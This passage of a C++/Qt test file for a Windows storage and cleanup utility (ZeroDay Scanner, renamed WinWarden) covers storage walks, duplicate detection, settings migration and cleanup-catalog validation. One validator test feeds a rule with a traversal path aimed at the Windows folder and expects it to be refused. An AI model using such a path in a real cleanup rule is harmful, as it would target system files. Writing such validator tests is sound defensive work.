            HANDLE sparse = CreateFileW(nativeTree("/Docs/sparse.img").c_str(), GENERIC_READ | GENERIC_WRITE, 0, nullptr, CREATE_NEW, 0, nullptr);
            DWORD returned = 0;
            LARGE_INTEGER size{}; size.QuadPart = 64LL * 1024 * 1024;
            check(sparse != INVALID_HANDLE_VALUE && DeviceIoControl(sparse, FSCTL_SET_SPARSE, nullptr, 0, nullptr, 0, &returned, nullptr) &&
                  SetFilePointerEx(sparse, size, nullptr, FILE_BEGIN) && SetEndOfFile(sparse), "Sparse fixture");
            if (sparse != INVALID_HANDLE_VALUE) CloseHandle(sparse);
            ++expectedFiles; expectedBytes += 64ULL * 1024 * 1024;
        }
        // A folder nobody may list; its file is not counted and the total is marked incomplete.
        const auto locked = nativeTree("/Locked");
        {
            ACL acl{};
            InitializeAcl(&acl, sizeof(acl), ACL_REVISION);
            SECURITY_DESCRIPTOR descriptor{};
            InitializeSecurityDescriptor(&descriptor, SECURITY_DESCRIPTOR_REVISION);
            SetSecurityDescriptorDacl(&descriptor, TRUE, &acl, FALSE);  // empty DACL: no access for anyone
            check(SetFileSecurityW(locked.c_str(), DACL_SECURITY_INFORMATION | PROTECTED_DACL_SECURITY_INFORMATION, &descriptor),
                  "Locked folder fixture");
        }
        --expectedFiles; expectedBytes -= 4096;
#endif
        zeroday::StorageController storage;
        bool finished = false;
        QObject::connect(&storage, &zeroday::StorageController::finished, [&](bool, const QString&) { finished = true; });
        check(!storage.start(root + "/does-not-exist"), "Storage refuses a missing folder");
        check(storage.start(tree), "Storage walk starts");
        check(!storage.start(tree), "Only one storage walk at a time");
        QElapsedTimer clock; clock.start();
        while (!finished && clock.elapsed() < 30000) { QCoreApplication::processEvents(); QThread::msleep(1); }
        storage.waitForIdle();
        QCoreApplication::processEvents();
        const auto summary = storage.summary();
        check(finished && storage.hasResult(), "Storage walk finishes");
        check(summary.value("files").toULongLong() == expectedFiles, "Storage counts each file once: " + summary.value("files").toString());
        check(summary.value("logical").toULongLong() == expectedBytes, "Storage logical bytes match the tree: " + summary.value("logical").toString());
#ifdef Q_OS_WIN
        check(summary.value("hardLinkDuplicates").toULongLong() == 1, "Hard link counted once");
        check(summary.value("onDisk").toULongLong() < summary.value("logical").toULongLong(), "Sparse file uses less space on disk");
        check(summary.value("unreadable").toULongLong() == 1 && !summary.value("complete").toBool(), "Unreadable folder marks totals incomplete");
        check(!storage.problems().isEmpty() && storage.problems().first().toMap().value("path").toString().endsWith("Locked"),
              "Unreadable folder is listed as not counted");
#endif
        QVariantMap categories;
        for (const auto& row : storage.categories()) categories.insert(row.toMap().value("key").toString(), row);
        check(categories.value("videos").toMap().value("files").toULongLong() == 2, "Videos counted by extension");
        check(categories.value("installers").toMap().value("files").toULongLong() == 1, "Executable in Downloads is an installer");
        check(storage.files().first().toMap().value("path").toString().endsWith(QDir::toNativeSeparators("/clip.mp4")) ||
              storage.files().first().toMap().value("path").toString().endsWith("sparse.img"), "Largest file listed first");
        storage.setFileGroup("category:videos");
        check(storage.files().size() == 2, "Category filter lists its files");
        storage.setFileGroup("bucket:0");
        check(storage.files().size() == 2, "Size-range filter lists tiny files");
        storage.setFileGroup({});
        storage.setOlderThanDays(1);
        check(storage.files().isEmpty(), "Freshly written files are not older than a day");
        storage.setOlderThanDays(0);
        storage.setQuery("notes");
        check(storage.files().size() == 1, "Path filter");
        storage.setQuery({});
        check(storage.breadcrumb().size() == 1 && !storage.folders().isEmpty(), "Folder view starts at the root");
        const auto first = storage.folders().first().toMap();
        storage.openFolder(first.value("index").toInt());
        check(storage.breadcrumb().size() == 2, "Opening a folder adds a breadcrumb");
        storage.openParent();
        check(storage.breadcrumb().size() == 1, "Up returns to the root");
        check(!storage.reveal(root + "/storage-tree/missing.bin"), "Reveal refuses missing items");
        {
            // Timing on a synthetic tree: 200 folders x 50 small files.
            const auto wide = root + "/storage-bench";
            for (int folder = 0; folder < 200; ++folder)
                for (int file = 0; file < 50; ++file) write(wide + QString("/d%1/f%2.txt").arg(folder).arg(file), "x");
            zeroday::storage::Analyzer bench(QDir::toNativeSeparators(wide).toStdString());
            std::atomic_bool stop{false};
            QElapsedTimer timer; timer.start();
            zeroday::walkStorage(wide, bench, stop);
            const auto ms = timer.elapsed();
            check(bench.summary().total.files == 10000 && bench.summary().folders == 200, "Benchmark tree fully counted");
            std::cout << "BENCH storage walk of 10,000 files in 200 folders: " << ms << " ms\n";
            QDir(wide).removeRecursively();
        }
        {
            // Protected locations (Windows, installed programs) are never entered or listed.
            const auto tree = root + "/storage-protected";
            write(tree + "/Programs/App/app.exe", QByteArray(4096, 'a'));
            write(tree + "/Programs/App/data.bin", QByteArray(8192, 'b'));
            write(tree + "/Mine/video.mp4", QByteArray(2048, 'c'));
            write(tree + "/Mine/Cache/blob_1", QByteArray(1024, 'd'));
            write(tree + "/Mine/install.log", QByteArray(100, 'e'));
            QDir().mkpath(tree + "/Mine/EmptyOne/EmptyInner");
            zeroday::protect::Exclusions exclusions;
            check(exclusions.add(QDir::fromNativeSeparators(tree + "/Programs/App").toStdString(),
                                 zeroday::protect::Reason::installed_program), "Synthetic install folder accepted");
            zeroday::storage::Analyzer guarded(QDir::toNativeSeparators(tree).toStdString());
            std::atomic_bool stop{false};
            zeroday::walkStorage(tree, guarded, stop, {}, exclusions);
            const auto& s = guarded.summary();
            check(s.total.files == 3 && s.protected_folders_skipped == 1, "Install folder not entered; its files not counted");
            bool listedProtected = false;
            for (const auto& entry : guarded.largest_files())
                if (entry.path.find("Programs") != std::string::npos) listedProtected = true;
            check(!listedProtected, "No file from a protected folder is listed");
            check(guarded.protected_skipped().size() == 1, "Skipped folder reported as skipped");
            check(s.categories[static_cast<std::size_t>(zeroday::storage::Category::cache)].files == 1 &&
                  s.categories[static_cast<std::size_t>(zeroday::storage::Category::logs)].files == 1, "Cache and log types counted");
            const auto empties = guarded.empty_folders(10);
            check(empties.size() == 1 && guarded.folder(empties.front()).name == "EmptyOne", "Outermost empty folder listed");
            zeroday::storage::Analyzer parentOnly(QDir::toNativeSeparators(tree).toStdString());
            zeroday::walkStorage(tree, parentOnly, stop, {}, exclusions);
            check(parentOnly.empty_folders(10).size() == 1, "Empty-folder list is stable");
            QDir(tree).removeRecursively();
        }
        {
            // v0.3.0 rename (ZeroDay Scanner -> WinWarden): workspace, settings and startup entry.
            const auto base = root + "/rename";
            const auto legacy = base + "/ZeroDayScanner/ZeroDayScanner", current = base + "/WinWarden/WinWarden";
            write(legacy + "/zeroday.sqlite3", "synthetic database");
            write(legacy + "/registry-backups/key.reg", "synthetic backup");
            auto choice = zeroday::resolveWorkspace(legacy, current);
            check(choice.moved && choice.path == current && QFile::exists(current + "/zeroday.sqlite3") &&
                  QFile::exists(current + "/registry-backups/key.reg") && !QFileInfo::exists(legacy) &&
                  !QFileInfo::exists(base + "/ZeroDayScanner"), "Old workspace moved whole to the new folder");
            write(legacy + "/zeroday.sqlite3", "older copy");
            choice = zeroday::resolveWorkspace(legacy, current);
            check(!choice.moved && choice.path == current && QFile::exists(legacy + "/zeroday.sqlite3"),
                  "An existing new workspace is used and the old one is left alone");
            QDir(base).removeRecursively();
            write(legacy + "/zeroday.sqlite3", "synthetic database");
            QFile blocker(base + "/WinWarden");  // a file where the new parent folder should be
            check(blocker.open(QIODevice::WriteOnly), "Fixture blocker");
            blocker.close();
            choice = zeroday::resolveWorkspace(legacy, current);
            check(!choice.moved && choice.path == legacy && !choice.note.isEmpty() && QFile::exists(legacy + "/zeroday.sqlite3"),
                  "When the move fails the old workspace stays in use, unsplit");
            check(zeroday::resolveWorkspace(base + "/none", base + "/fresh").path == base + "/fresh", "A first install uses the new folder");
            QDir(base).removeRecursively();
            QSettings oldSettings(base + "/old.ini", QSettings::IniFormat), newSettings(base + "/new.ini", QSettings::IniFormat);
            oldSettings.setValue("elevation/promptAtLaunch", false);
            oldSettings.setValue("ui/theme", "dark");
            check(zeroday::migrateSettings(oldSettings, newSettings) == 2 && newSettings.value("ui/theme").toString() == "dark" &&
                  !newSettings.value("elevation/promptAtLaunch").toBool() && oldSettings.allKeys().isEmpty(), "Settings carried over once");
            oldSettings.setValue("ui/theme", "light");
            check(zeroday::migrateSettings(oldSettings, newSettings) == 0 && newSettings.value("ui/theme").toString() == "dark",
                  "Existing new settings are never overwritten");
            FakeStartupBackend oldEntry, newEntry;
            check(zeroday::migrateLegacyStartupEntry(oldEntry, newEntry, "C:/Program Files/WinWarden/WinWarden.exe").isEmpty() &&
                  newEntry.writes == 0 && !newEntry.present, "No old startup entry: nothing is created");
            oldEntry.present = true;
            oldEntry.stored = "\"C:\\Program Files\\ZeroDay Scanner\\zeroday_scanner.exe\" --background --no-elevate";
            check(zeroday::migrateLegacyStartupEntry(oldEntry, newEntry, "C:/Program Files/WinWarden/WinWarden.exe").isEmpty() &&
                  !oldEntry.present && newEntry.stored == "\"C:\\Program Files\\WinWarden\\WinWarden.exe\" --background --no-elevate",
                  "An old startup entry moves to the new name and program");
            FakeStartupBackend failingOld, failingNew;
            failingOld.present = true;
            failingNew.failWrites = true;
            check(!zeroday::migrateLegacyStartupEntry(failingOld, failingNew, "C:/Program Files/WinWarden/WinWarden.exe").isEmpty() &&
                  failingOld.present, "If the new entry can't be written the old one is kept");
            QDir(base).removeRecursively();
        }
        {
            // Duplicates: a stray package.json in a home folder must not hide the whole profile,
            // and a copy inside a protected install folder is never listed.
            const auto home = root + "/dupe-home";
            const QByteArray payload(128 * 1024, 'q');
            write(home + "/package.json", "{}");
            write(home + "/Documents/report.pdf", payload);
            write(home + "/Downloads/report (1).pdf", payload);
            write(home + "/Apps/Tool/report.pdf", payload);
            write(home + "/.toolcache/report.pdf", payload);
            zeroday::DuplicateScanOptions options;
            options.roots = {home};
            options.protectedLocations.add(QDir::fromNativeSeparators(home + "/Apps/Tool").toStdString(),
                                           zeroday::protect::Reason::installed_program);
            std::atomic_bool stop{false};
            const auto blocked = zeroday::runDuplicateScan(options, stop);
            check(blocked.groups.isEmpty() && blocked.excluded[static_cast<std::size_t>(zeroday::dupes::Reason::code_project)] == 1,
                  "Without the profile rule a stray package.json hides the folder");
            options.neverProjectFolders = {home};
            const auto found = zeroday::runDuplicateScan(options, stop);
            check(found.groups.size() == 1 && found.groups.first().copies.size() == 2,
                  "Home folder with a package.json is still compared; protected copy left out");
            check(found.excluded[static_cast<std::size_t>(zeroday::dupes::Reason::installed_program)] == 1, "Install folder counted as skipped");
            check(found.excluded[static_cast<std::size_t>(zeroday::dupes::Reason::tool_data)] == 1, "Hidden profile tool folder skipped as tool data");
            QDir(home).removeRecursively();
        }
        {
            // Program folders without an install record count as installed (synthetic folders).
            const auto base = root + "/program-folders";
            write(base + "/Programs/Antigravity/Antigravity.exe", "synthetic");
            write(base + "/Programs/Ollama/ollama.exe", "synthetic");
            write(base + "/drive/xampp/uninstall.exe", "synthetic");
            write(base + "/drive/Qt/6.8.3/bin/qmake.exe", "synthetic");
            write(base + "/drive/Projects/readme.txt", "synthetic");
            const auto found = zeroday::detectProgramFolders({base + "/Programs"}, {base + "/drive"});
            QStringList names;
            for (const auto& app : found) names << QString::fromStdString(app.name);
            names.sort();
            check(names == QStringList{"Antigravity", "Ollama", "xampp"}, "Per-user programs and folders with an uninstaller are installed: " + names.join(','));
            check(std::all_of(found.begin(), found.end(), [](const auto& app) { return app.uninstall_target.empty() && !app.install_location.empty(); }),
                  "Detected folders have a location and no uninstall target");
            QDir(base).removeRecursively();
        }
        {
            // Duplicates never offer program files outside Downloads, Desktop and Temp
            // (owner's PC, 2026-12-11: qmake.exe was removed as a copy of qmake6.exe in a Qt SDK).
            // In the working folder: everything under %TEMP% counts as "Temp", where program copies are offered.
            const auto tree = QDir::current().filePath("dupe-programs-" + uuid());
            const QByteArray binary(96 * 1024, 'x');
            write(tree + "/Qt/bin/qmake.exe", binary);
            write(tree + "/Qt/bin/qmake6.exe", binary);
            write(tree + "/Downloads/setup.exe", binary + "d");
            write(tree + "/Downloads/setup (1).exe", binary + "d");
            zeroday::DuplicateScanOptions options;
            options.roots = {tree};
            std::atomic_bool stop{false};
            const auto result = zeroday::runDuplicateScan(options, stop);
            check(result.groups.size() == 1 && result.groups.first().copies.size() == 2 &&
                  result.groups.first().copies.first().path.contains("Downloads"), "Only the duplicated installers in Downloads are offered");
            check(result.excluded[static_cast<std::size_t>(zeroday::dupes::Reason::program_file)] == 2, "SDK program files counted as skipped");
            QDir(tree).removeRecursively();
        }
        {
            // Installed-app history: an app seen earlier and gone now is reported once, then cleared.
            std::vector<zeroday::leftovers::InstalledApp> apps(2);
            apps[0].name = "Fixture Editor"; apps[0].publisher = "Fixture Ltd";
            apps[1].name = "Fixture Player 2"; apps[1].publisher = "Fixture Ltd";
            auto first = zeroday::updateInstalledAppHistory(dbPath, apps, "2026-12-01T00:00:00Z");
            check(first.error.isEmpty() && first.recorded == 2 && first.gone.isEmpty(), "First history run records apps: " + first.error);
            apps.pop_back();
            auto second = zeroday::updateInstalledAppHistory(dbPath, apps, "2026-12-02T00:00:00Z");
            check(second.gone == QStringList{"Fixture Player 2"}, "Uninstalled app recognised as gone");
            auto empty = zeroday::updateInstalledAppHistory(dbPath, {}, "2026-12-03T00:00:00Z");
            check(empty.gone.size() == 1, "An empty uninstall list never marks every app gone");
            apps.push_back({}); apps.back().name = "Fixture Player 2";
            auto third = zeroday::updateInstalledAppHistory(dbPath, apps, "2026-12-04T00:00:00Z");
            check(third.gone.isEmpty(), "Reinstalled app is installed again");
            check(zeroday::clearInstalledAppHistory(dbPath).isEmpty() &&
                  zeroday::updateInstalledAppHistory(dbPath, {}, "2026-12-05T00:00:00Z").recorded == 0, "History can be cleared");
        }
#ifdef Q_OS_WIN
        {
            // Restore access so the fixture can be removed.
            SECURITY_DESCRIPTOR descriptor{};
            InitializeSecurityDescriptor(&descriptor, SECURITY_DESCRIPTOR_REVISION);
            SetSecurityDescriptorDacl(&descriptor, TRUE, nullptr, FALSE);  // NULL DACL: inherit-style full access
            SetFileSecurityW(locked.c_str(), DACL_SECURITY_INFORMATION | UNPROTECTED_DACL_SECURITY_INFORMATION, &descriptor);
        }
#endif
    }
    {
        // Duplicate finder (M14): synthetic tree, read-only. It lives in the test's working
        // folder, because everything under %TEMP% is inside AppData, a protected location
        // where Smart select never marks copies.
        const auto tree = QDir::current().filePath("dupe-fixture-" + uuid());
        const auto bytes = [](char seed, int size) {
            QByteArray data(size, '\0');
            for (int i = 0; i < size; ++i) data[i] = static_cast<char>(seed + (i * 31) % 97);
            return data;
        };
        const auto photo = bytes('a', 200 * 1024);
        const auto video = bytes('v', 1024 * 1024);
        auto nearly = bytes('n', 300 * 1024);
        write(tree + "/A/photo.jpg", photo);
        write(tree + "/B/photo-copy.jpg", photo);
        write(tree + "/V1/clip.mp4", video);
        write(tree + "/V2/clip.mp4", video);
        write(tree + "/V3/clip (1).mp4", video);
        write(tree + "/N/one.bin", nearly);
        nearly[150 * 1024] = static_cast<char>(nearly[150 * 1024] + 1);  // same size and ends, different middle
        write(tree + "/N/two.bin", nearly);
        write(tree + "/S/.env", bytes('e', 70 * 1024));
        write(tree + "/S2/.env", bytes('e', 70 * 1024));
        write(tree + "/code/node_modules/pkg/a.bin", photo);
        write(tree + "/project/package.json", "{}");
        write(tree + "/project/copy.jpg", photo);
        write(tree + "/small/a.txt", bytes('s', 1024));
        write(tree + "/small/b.txt", bytes('s', 1024));
        write(tree + "/empty/a", "");
        write(tree + "/empty/b", "");
        const auto setModified = [&](const QString& path, qint64 seconds) {
            QFile file(path);
            check(file.open(QIODevice::ReadWrite) &&
                  file.setFileTime(QDateTime::fromSecsSinceEpoch(seconds, QTimeZone::UTC), QFileDevice::FileModificationTime),
                  "Set fixture time: " + path);
        };
        setModified(tree + "/V1/clip.mp4", 1600000000);
        setModified(tree + "/V2/clip.mp4", 1700000000);
        setModified(tree + "/V3/clip (1).mp4", 1650000000);
#ifdef Q_OS_WIN
        check(CreateHardLinkW(QDir::toNativeSeparators(tree + "/A/photo-link.jpg").toStdWString().c_str(),
                              QDir::toNativeSeparators(tree + "/A/photo.jpg").toStdWString().c_str(), nullptr), "Duplicate hard-link fixture");
#endif
        zeroday::DuplicateController dupes(dbPath, nullptr);
        auto runOnce = [&] {
            bool done = false;
            const auto connection = QObject::connect(&dupes, &zeroday::DuplicateController::finished, [&](bool, const QString&) { done = true; });
            const bool started = dupes.start({tree});
            QElapsedTimer clock; clock.start();
            while (started && !done && clock.elapsed() < 30000) { QCoreApplication::processEvents(); QThread::msleep(1); }
            dupes.waitForIdle();
            QCoreApplication::processEvents();
            QObject::disconnect(connection);
            return started && done;
        };
        check(!dupes.start({root + "/missing-folder"}), "Duplicate search refuses a missing folder");
        check(runOnce(), "Duplicate search finishes");
        auto& model = dupes.model();
        auto summary = dupes.summary();
        check(summary.value("groups").toInt() == 2, "Two duplicate groups: " + summary.value("groups").toString());
        check(summary.value("files").toInt() == 5, "Five files in groups (hard link collapsed): " + summary.value("files").toString());
        check(summary.value("wasted").toULongLong() == 2ULL * 1024 * 1024 + 200 * 1024, "Wasted bytes keep one copy per group");
        const auto row = [&](int r, int role) { return model.data(model.index(r), role); };
        check(row(0, zeroday::DuplicateGroupModel::CopyCountRole).toInt() == 3, "Largest waste is listed first");
        QStringList coverage;
        for (const auto& item : dupes.coverage()) coverage << item.toMap().value("label").toString() + "=" + item.toMap().value("count").toString();
        const auto joined = coverage.join("; ");
        check(joined.contains("Secret or configuration file=2"), "Secrets excluded and counted: " + joined);
        check(joined.contains("Dependency or build folder=1"), "node_modules excluded and counted: " + joined);
        check(joined.contains("Code project=1"), "Code project skipped as a unit: " + joined);
        check(joined.contains("Smaller than the minimum size=2") && joined.contains("Empty file=2"), "Small and empty files skipped: " + joined);
#ifdef Q_OS_WIN
        check(joined.contains("Hard-linked names"), "Hard links reported, not counted as duplicates: " + joined);
#endif
        // Smart select: keep newest; the keep-one invariant cannot be broken by hand.
        dupes.smartSelect(0);
        summary = dupes.summary();
        check(summary.value("selectedFiles").toInt() == 3, "Smart select marks all but one copy per group");
        const auto copies = row(0, zeroday::DuplicateGroupModel::CopiesRole).toList();
        int kept = -1;
        for (int i = 0; i < copies.size(); ++i) if (!copies[i].toMap().value("remove").toBool()) kept = i;
        check(kept >= 0 && copies[kept].toMap().value("path").toString().contains("V2"), "Newest modified copy is kept");
        check(!dupes.setRemove(0, kept, true), "Removing the last kept copy is refused");
        check(dupes.status().contains("at least one"), "Refusal explains the keep-one rule");
        check(dupes.setRemove(0, (kept + 1) % 3, false) && dupes.setRemove(0, kept, true), "Swapping the kept copy by hand works");
        dupes.clearSelection();
        check(dupes.summary().value("selectedFiles").toInt() == 0, "Clear marks");
        dupes.setFilter({}, {}, ".jpg", 0);
        check(dupes.summary().value("shown").toInt() == 1, "Extension filter");
        dupes.setFilter({}, {}, {}, 1);
        check(dupes.summary().value("shown").toInt() == 1, "Minimum size filter");
        dupes.setFilter({}, {}, {}, 0);
        // Second run reuses cached hashes for unchanged files.
        check(runOnce() && dupes.status().contains("reused") && !dupes.status().contains("(0 reused)"), "Second search reuses hashes: " + dupes.status());
        dupes.setExcludeSecrets(false);
        check(runOnce() && dupes.summary().value("groups").toInt() == 3, "Turning off the secret rule includes .env files");
        // The same files under AppData are found but never pre-selected.
        const auto guarded = root + "/AppData-guard";
        write(guarded + "/one.bin", video);
        write(guarded + "/two.bin", video);
        zeroday::DuplicateController protectedRun(dbPath, nullptr);
        bool protectedDone = false;
        QObject::connect(&protectedRun, &zeroday::DuplicateController::finished, [&](bool, const QString&) { protectedDone = true; });
        check(protectedRun.start({guarded}), "Protected-location search starts");
        QElapsedTimer protectedClock; protectedClock.start();
        while (!protectedDone && protectedClock.elapsed() < 30000) { QCoreApplication::processEvents(); QThread::msleep(1); }
        protectedRun.waitForIdle();
        QCoreApplication::processEvents();
        protectedRun.smartSelect(0);
        check(protectedRun.summary().value("groups").toInt() == 1 && protectedRun.summary().value("selectedFiles").toInt() == 0,
              "Copies under AppData are never pre-selected");
        QDir(tree).removeRecursively();
    }
    {
        // Storage & cache scan (M15): the built-in catalog validates; bad catalogs are refused;
        // a synthetic environment (template variables point at fixture folders, a fake process
        // list and a fake Recycle Bin) is measured from metadata only. Nothing is removed.
        const auto builtIn = zeroday::loadBuiltInCleanupCatalog();
        check(builtIn.ok() && builtIn.catalog.rules.size() >= 30, "Built-in cleanup catalog is valid: " + builtIn.issues.join("; "));
        bool grok = false;
        for (const auto& rule : builtIn.catalog.rules) grok = grok || QString::fromStdString(rule.app + rule.id).contains("grok", Qt::CaseInsensitive);
        check(!grok, "Catalog has no Grok entries");
        const auto badJson = zeroday::parseCleanupCatalog(R"({"schema":"zeroday.cleanup-rules","version":1,"provenance":"x","extra":1,
            "rules":[{"id":"a","app":"A","view":"caches","group":"system","tier":"bogus","paths":["%APPDATA%\\x"],"provenance":"p","colour":"red"},
                     {"id":"b","app":"B","view":"caches","group":"system","tier":"cache","paths":"%APPDATA%","provenance":"p","min_age_days":1.5},
                     {"id":"c","app":"C","view":"caches","group":"system","tier":"cache","paths":["%APPDATA%\\..\\..\\Windows"],"provenance":"p"}]})");
        const auto issues = badJson.issues.join("\n");
        check(!badJson.ok() && badJson.catalog.rules.empty(), "Invalid catalog is refused entirely");
        check(issues.contains("unknown field 'extra'") && issues.contains("unknown field 'colour'"), "Unknown fields reported: " + issues);
        check(issues.contains("unknown tier 'bogus'") && issues.contains("paths must be an array") && issues.contains("min_age_days must be a whole number"), "Wrong types reported");
        check(issues.contains("invalid segment"), "Traversal path reported");
        check(!zeroday::parseCleanupCatalog("not json").ok(), "Malformed JSON refused");

        const auto env = root + "/cleanup-env";
        const auto local = env + "/Local", roaming = env + "/Roaming", profile = env + "/Profile", appData = env + "/ZeroDay";
        const auto now = QDateTime::currentSecsSinceEpoch();
        const auto aged = [&](const QString& path, const QByteArray& data, qint64 days) {
            write(path, data);
            QFile file(path);
            check(file.open(QIODevice::ReadWrite) &&
                  file.setFileTime(QDateTime::fromSecsSinceEpoch(now - days * 86400, QTimeZone::UTC), QFileDevice::FileModificationTime),
                  "Set cleanup fixture time: " + path);
        };
        aged(local + "/Tool/Cache/old-a.bin", QByteArray(3000, 'a'), 10);
        aged(local + "/Tool/Cache/sub/old-b.bin", QByteArray(2000, 'b'), 40);
        aged(local + "/Tool/Cache/recent.bin", QByteArray(500, 'r'), 0);
        aged(local + "/Tool/Cache/settings.json", QByteArray(100, 's'), 50);
        aged(local + "/Outside/huge.bin", QByteArray(9000, 'o'), 50);
        aged(roaming + "/Editor/Cache/data_0", QByteArray(700, 'e'), 5);
        aged(profile + "/.models/weights.bin", QByteArray(900, 'm'), 5);
        aged(profile + "/.store/component.bin", QByteArray(800, 's'), 5);
        aged(local + "/Browser/User Data/Default/Cache/f_1", QByteArray(100, '1'), 5);
        aged(local + "/Browser/User Data/Profile 1/Cache/f_2", QByteArray(200, '2'), 5);
        aged(local + "/Browser/User Data/Profile 1/Other/f_3", QByteArray(400, '3'), 5);
        aged(profile + "/.tool/projects/C--work-alpha/one.jsonl", QByteArray(1500, 'j'), 3);
        aged(profile + "/.tool/projects/C--work-beta/two.jsonl", QByteArray(2500, 'j'), 60);
        aged(profile + "/.tool/projects/C--work-beta/notes.txt", QByteArray(50, 't'), 60);
        aged(appData + "/logs/zeroday.log", QByteArray(300, 'z'), 45);
        aged(appData + "/logs/zeroday-old.log", QByteArray(600, 'z'), 45);
        aged(appData + "/logs/zeroday-new.log", QByteArray(60, 'z'), 2);
        aged(local + "/Tool/logs/app.log", QByteArray(80, 'l'), 90);
#ifdef Q_OS_WIN
        // A junction inside a cache folder must not be followed.
        const auto junction = local + "/Tool/Cache/linked";
        QDir().mkpath(junction);
        bool junctionMade = false;
        if (HANDLE h = CreateFileW(QDir::toNativeSeparators(junction).toStdWString().c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING,
                                   FILE_FLAG_OPEN_REPARSE_POINT | FILE_FLAG_BACKUP_SEMANTICS, nullptr); h != INVALID_HANDLE_VALUE) {
            const auto print = QDir::toNativeSeparators(local + "/Outside");
            const auto substitute = QString("\\??\\") + print;
            const auto subBytes = substitute.size() * 2, printBytes = print.size() * 2;
            QByteArray buffer(16 + subBytes + 2 + printBytes + 2, '\0');
            const DWORD tag = IO_REPARSE_TAG_MOUNT_POINT;
            const WORD dataSize = static_cast<WORD>(buffer.size() - 8), subOffset = 0, subLength = static_cast<WORD>(subBytes),
                printOffset = static_cast<WORD>(subBytes + 2), printLength = static_cast<WORD>(printBytes);
            std::memcpy(buffer.data(), &tag, 4); std::memcpy(buffer.data() + 4, &dataSize, 2);
            std::memcpy(buffer.data() + 8, &subOffset, 2); std::memcpy(buffer.data() + 10, &subLength, 2);
            std::memcpy(buffer.data() + 12, &printOffset, 2); std::memcpy(buffer.data() + 14, &printLength, 2);
            std::memcpy(buffer.data() + 16, substitute.utf16(), subBytes);
            std::memcpy(buffer.data() + 16 + printOffset, print.utf16(), printBytes);
            DWORD returned = 0;
            junctionMade = DeviceIoControl(h, FSCTL_SET_REPARSE_POINT, buffer.data(), static_cast<DWORD>(buffer.size()), nullptr, 0, &returned, nullptr) != FALSE;
            CloseHandle(h);
        }
        check(junctionMade, "Cleanup junction fixture created");
#endif
        const auto makeRule = [](const char* id, zeroday::cleanup::View view, zeroday::cleanup::Tier tier, const char* group,
                                 std::vector<std::string> paths) {
            zeroday::cleanup::Rule rule;
            rule.id = id; rule.app = id; rule.view = view; rule.tier = tier; rule.group = group; rule.paths = std::move(paths);
            rule.provenance = "Synthetic fixture";
            if (tier == zeroday::cleanup::Tier::report_only) rule.guidance = "Synthetic guidance";
            return rule;
        };
        using zeroday::cleanup::View; using zeroday::cleanup::Tier;
        zeroday::cleanup::Catalog catalog;
        catalog.schema = "zeroday.cleanup-rules"; catalog.version = 1; catalog.provenance = "Synthetic";
        auto toolCache = makeRule("tool.cache", View::caches, Tier::cache, "developer", {"%LOCALAPPDATA%\\Tool\\Cache"});
        toolCache.min_age_days = 1;
        catalog.rules.push_back(toolCache);
        auto editor = makeRule("editor.cache", View::caches, Tier::cache, "developer", {"%APPDATA%\\Editor\\Cache"});
        editor.processes = {"FixtureEditor.exe"};
        catalog.rules.push_back(editor);
        catalog.rules.push_back(makeRule("browser.cache", View::caches, Tier::regenerable, "browser", {"%LOCALAPPDATA%\\Browser\\User Data\\*\\Cache"}));
        catalog.rules.push_back(makeRule("missing.cache", View::caches, Tier::cache, "developer", {"%LOCALAPPDATA%\\NotInstalled\\Cache", "%LOCALAPPDATA%\\Tool\\nothing"}));
        catalog.rules.push_back(makeRule("models.guide", View::caches, Tier::report_only, "ai", {"%USERPROFILE%\\.models"}));
        auto store = makeRule("store.guide", View::caches, Tier::report_only, "system", {"%USERPROFILE%\\.store"});
        store.measure = false;  // like WinSxS: guidance only, never summed
        catalog.rules.push_back(store);
        auto bin = makeRule("recycle", View::caches, Tier::cache, "system", {});
        bin.source = zeroday::cleanup::Source::recycle_bin;
        catalog.rules.push_back(bin);
        auto transcripts = makeRule("tool.transcripts", View::history, Tier::history, "ai", {"%USERPROFILE%\\.tool\\projects"});
        transcripts.include = {"*.jsonl"};
        catalog.rules.push_back(transcripts);
        auto ownLogs = makeRule("zeroday.logs", View::logs, Tier::cache, "zeroday", {"%ZERODAY_DATA%\\logs"});
        ownLogs.include = {"*.log"};
        catalog.rules.push_back(ownLogs);
        auto toolLogs = makeRule("tool.logs", View::logs, Tier::cache, "apps", {"%LOCALAPPDATA%\\Tool\\logs"});
        toolLogs.processes = {"FixtureEditor.exe"};
        catalog.rules.push_back(toolLogs);
        check(zeroday::cleanup::validate(catalog).empty(), "Synthetic cleanup catalog is valid");

        zeroday::CleanupEnvironment fixtureEnv;
        fixtureEnv.variables = {{"LOCALAPPDATA", local}, {"APPDATA", roaming}, {"USERPROFILE", profile}, {"ZERODAY_DATA", appData}};
        fixtureEnv.running = {"explorer.exe", "fixtureeditor.EXE"};
        fixtureEnv.recycleBin = [] { return std::optional<zeroday::RecycleBinInfo>(zeroday::RecycleBinInfo{4096, 2}); };
        fixtureEnv.currentLog = appData + "/logs/zeroday.log";
        fixtureEnv.nowSecs = now;
        zeroday::CleanupController cleanup(QString(), nullptr);
        check(cleanup.catalogIssues().isEmpty() && cleanup.ruleCount() >= 30, "Controller loads the built-in catalog");
        cleanup.setCatalog(catalog);
        cleanup.setTestEnvironment(fixtureEnv);
        bool cleanupDone = false;
        QObject::connect(&cleanup, &zeroday::CleanupController::finished, [&](bool, const QString& text) {
            cleanupDone = true;
            check(!text.contains(root) && !text.contains(QDir::toNativeSeparators(root)), "Cleanup notification has counts only");
        });
        check(cleanup.start(), "Cleanup scan starts");
        check(!cleanup.start(), "Second cleanup scan refused while busy");
        QElapsedTimer cleanupClock; cleanupClock.start();
        while (!cleanupDone && cleanupClock.elapsed() < 30000) { QCoreApplication::processEvents(); QThread::msleep(1); }
        cleanup.waitForIdle();
        QCoreApplication::processEvents();
        check(cleanupDone && cleanup.hasResult(), "Cleanup scan finishes");
        auto& rules = cleanup.ruleModel();
        check(rules.rowCount() == 7, "Caches view lists the seven caches rules");
        const auto ruleRow = [&](const QString& id) {
            for (int r = 0; r < rules.rowCount(); ++r) if (rules.data(rules.index(r), zeroday::CleanupRuleModel::IdRole).toString() == id) return r;
            return -1;
        };
        const auto ruleValue = [&](const QString& id, int role) { return rules.data(rules.index(ruleRow(id)), role); };
        using RM = zeroday::CleanupRuleModel;
        check(ruleValue("tool.cache", RM::StateRole).toString() == "measured", "Tool cache measured: " + ruleValue("tool.cache", RM::ReasonRole).toString());
        check(ruleValue("tool.cache", RM::FilesRole).toULongLong() == 2 && ruleValue("tool.cache", RM::BytesRole).toULongLong() == 5000,
